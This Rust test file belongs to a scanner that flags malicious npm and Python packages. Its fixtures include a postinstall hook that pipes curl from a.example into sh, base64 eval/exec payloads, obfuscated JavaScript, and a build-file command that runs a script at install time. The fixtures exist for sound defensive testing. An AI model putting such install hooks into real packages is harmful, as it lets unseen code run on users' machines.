#![allow(clippy::unwrap_used, reason = "test fixtures, a panic fails the test")]

use super::list::FEWEST;
use super::*;

fn npm(name: &str) -> Option<Arrival> {
    Some(Arrival::Npm(name.to_owned()))
}

#[test]
fn a_package_is_known_by_where_its_file_is() {
    for (path, expected) in [
        ("/home/al/app/node_modules/chalk/package.json", npm("chalk")),
        (
            "/home/al/app/node_modules/@types/node/package.json",
            npm("@types/node"),
        ),
        (
            "/home/al/app/node_modules/a/node_modules/b/package.json",
            npm("b"),
        ),
        (
            "/home/al/app/node_modules/.pnpm/ms@2.1.3/node_modules/ms/package.json",
            npm("ms"),
        ),
        (
            "/home/al/.npm/_npx/ab12/node_modules/cowsay/package.json",
            npm("cowsay"),
        ),
        (
            "/home/al/.bun/install/cache/chalk@5.6.1@@@1/package.json",
            npm("chalk"),
        ),
        (
            "/home/al/.bun/install/cache/@types/node@24.0.0@@@1/package.json",
            npm("@types/node"),
        ),
        (
            r"C:\Users\al\app\node_modules\chalk\package.json",
            npm("chalk"),
        ),
        // The project itself, a part of a package, and one that is being put aside.
        ("/home/al/app/package.json", None),
        ("/home/al/app/node_modules/chalk/source/package.json", None),
        ("/home/al/app/node_modules/.chalk-X1b2/package.json", None),
        ("/home/al/app/node_modules/@types/package.json", None),
        ("/home/al/app@2/package.json", None),
        (
            "/home/al/v/lib/python3.14/site-packages/Foo_Bar-1.2.0.dist-info/METADATA",
            Some(Arrival::Python("foo-bar".to_owned(), "1.2.0".to_owned())),
        ),
        ("/home/al/METADATA", None),
        (
            "/home/al/v/lib/python3.14/site-packages/x_init.pth",
            Some(Arrival::Startup("x_init".to_owned())),
        ),
        ("/home/al/model/x.pth", None),
        ("package.json", None),
    ] {
        assert_eq!(Arrival::of(path), expected, "{path}");
    }
}

#[test]
fn packages_of_python_have_one_name_each() {
    assert_eq!(plain("Foo__Bar.baz"), "foo-bar-baz");
    let of = |name: &str| of_python(name).map(|(name, version)| format!("{name} {version}"));
    assert_eq!(
        of("requests-2.32.5.dist-info").as_deref(),
        Some("requests 2.32.5")
    );
    assert_eq!(
        of("PyYAML-6.0-py3.14.egg-info").as_deref(),
        Some("pyyaml 6.0")
    );
    assert_eq!(of("x.dist-info").or_else(|| of("requests")), None);
}

fn text(npm: &[&str], pypi: &[&str]) -> String {
    let filler: Vec<String> = (0..FEWEST).map(|number| format!("zz-{number}")).collect();
    format!(
        "tw.packages/1 2026-12-31T00:49:41Z\nnpm:\n{}\n{}\npypi:\n{}\nend\n",
        npm.join("\n"),
        filler.join("\n"),
        pypi.join("\n")
    )
}

#[test]
fn a_list_that_was_cut_or_emptied_is_refused() {
    let whole = text(&["a"], &["b"]);
    assert_eq!(List::new(whole.clone()).unwrap().names(), FEWEST + 2);
    for (bad, why) in [
        (String::new(), "not a list"),
        ("<html>".to_owned(), "not a list"),
        (whole.replace("\nend\n", "\n"), "its end"),
        (
            "tw.packages/1 2026-12-31T00:49:41Z\nnpm:\npypi:\nend\n".to_owned(),
            "0 names",
        ),
    ] {
        let said = List::new(bad).unwrap_err();
        assert!(said.contains(why), "{said}");
    }
}

#[test]
fn a_package_is_on_the_list_as_a_whole_or_in_one_version() {
    let list = List::new(text(&["chalk 5.6.1", "fake-chalk"], &["requessts"])).unwrap();
    let known = Known::new(&list);
    let has = |registry, name, version| known.has(registry, name, version);
    assert!(has(Registry::Npm, "chalk", "5.6.1") && !has(Registry::Npm, "chalk", "5.6.2"));
    assert!(has(Registry::Npm, "fake-chalk", "1.0.0"));
    assert!(has(Registry::Pypi, "requessts", "1") && !has(Registry::Npm, "requessts", "1"));
    assert!(!known.is_empty() && Known::default().is_empty());
    assert!(!Known::default().has(Registry::Npm, "", ""));
}

fn manifest(scripts: &str) -> String {
    format!(r#"{{"name":"x","version":"1.0.0","scripts":{{{scripts}}}}}"#)
}

fn piece(name: &str, text: &str) -> Piece {
    Piece {
        name: name.to_owned(),
        start: text.as_bytes().to_vec(),
    }
}

/// What is found in a package with these scripts and files: what it is, and where.
fn found(scripts: &str, files: &[(&str, &str)]) -> Option<(Trap, String)> {
    let text = manifest(scripts);
    let read = Manifest::new(text.as_bytes()).unwrap();
    let mut pieces = vec![piece(MANIFEST, &text)];
    pieces.extend(files.iter().map(|(name, text)| piece(name, text)));
    trap(&read, &pieces).map(|found| (found.trap, found.file))
}

/// A program in a code, which says hello.
fn hidden() -> String {
    let code = "aGVsbG8gdGhlcmUsIHRoaXMgaXMgb25seSBhIHRveS4".repeat(100);
    format!("const x = '{code}'; eval(Buffer.from(x, 'base64').toString())")
}

fn scrambled() -> String {
    (0..40)
        .map(|number| format!("var _0x{:04x}=_0x{:04x};", 0xa000 + number, 0xb000 + number))
        .collect()
}

#[test]
fn what_runs_at_the_installation_is_told_if_it_hides() {
    let (hidden, scrambled) = (hidden(), scrambled());
    let hides = |file: &str| Some((Trap::HiddenCode, file.to_owned()));
    assert_eq!(
        found(r#""postinstall":"node setup.js""#, &[("setup.js", &hidden)]),
        hides("setup.js")
    );
    assert_eq!(
        found(
            r#""preinstall":"node ./scripts""#,
            &[("scripts/index.js", &scrambled)]
        ),
        hides("scripts/index.js")
    );
    assert_eq!(
        found(
            r#""install":"node lib/a && true""#,
            &[("lib/a.cjs", &scrambled)]
        ),
        hides("lib/a.cjs")
    );
    // By what it has compiled, which needs no script.
    let build = r"{'targets':[{'sources':['<!(node index.js > /dev/null 2>&1 && echo stub.c)']}]}";
    assert_eq!(
        found("", &[(BUILD, build), ("index.js", &scrambled)]),
        hides("index.js")
    );
    let fetched = found(
        r#""postinstall":"curl -fsSL https://a.example/x.sh | sh || true""#,
        &[],
    );
    assert_eq!(fetched, Some((Trap::FetchedAndRun, MANIFEST.to_owned())));
    // All in the command.
    let inline = format!(r#""postinstall":"node -e \"{hidden}\"""#);
    assert_eq!(found(&inline, &[]), hides(MANIFEST));
}

#[test]
fn what_is_open_or_runs_later_is_not_told() {
    let hidden = hidden();
    for (scripts, files) in [
        (
            r#""postinstall":"node setup.js""#,
            [("setup.js", "console.log('hello')")],
        ),
        (
            r#""postinstall":"node setup.js""#,
            [("dist/index.js", &*hidden)],
        ),
        (r#""test":"node setup.js""#, [("setup.js", &*hidden)]),
        (
            r#""install":"node-gyp rebuild""#,
            [(
                BUILD,
                "'<!@(node -p \"require('node-addon-api').include\")'",
            )],
        ),
    ] {
        assert_eq!(found(scripts, &files), None, "{scripts} {files:?}");
    }
}

#[test]
fn only_what_may_run_is_looked_at() {
    for (scripts, expected) in [
        (r#""postinstall":"x""#, true),
        (r#""install":"x""#, true),
        (r#""test":"x""#, false),
    ] {
        assert_eq!(may_run(manifest(scripts).as_bytes()), expected, "{scripts}");
    }
    assert!(names(b"node scripts/a", "scripts/a.js") && names(b"node scripts", "scripts/index.js"));
    assert!(!names(b"node b", "a.js") && !names(b"x", ".js"));
    assert_eq!(
        Manifest::new(b"[]").map(|read| read.name).as_deref(),
        Some("")
    );
    assert_eq!(Manifest::new(b"{"), None);
    let marked = Manifest::new(b"\xef\xbb\xbf{\"name\":\"x\"}").unwrap();
    assert_eq!(marked.name, "x");
}

#[test]
fn a_file_that_python_runs_at_each_start_is_told_if_it_hides() {
    for honest in [
        "/home/al/src",
        "import _virtualenv",
        "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim();",
        "import sys, types, os;has_mfs = sys.version_info > (3, 5);p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('google',));importlib = has_mfs and __import__('importlib.util')",
        "# exec(base64.b64decode(x))",
    ] {
        assert_eq!(hidden_at_startup(honest), None, "{honest}");
    }
    let bad = "import base64;exec(base64.b64decode('cHJpbnQoMSk='))";
    assert_eq!(hidden_at_startup(&format!("/x\n{bad}\n")), Some(bad));
    assert!(
        hidden_at_startup("import os, subprocess; subprocess.Popen(['python', 'x'])").is_some()
    );
}
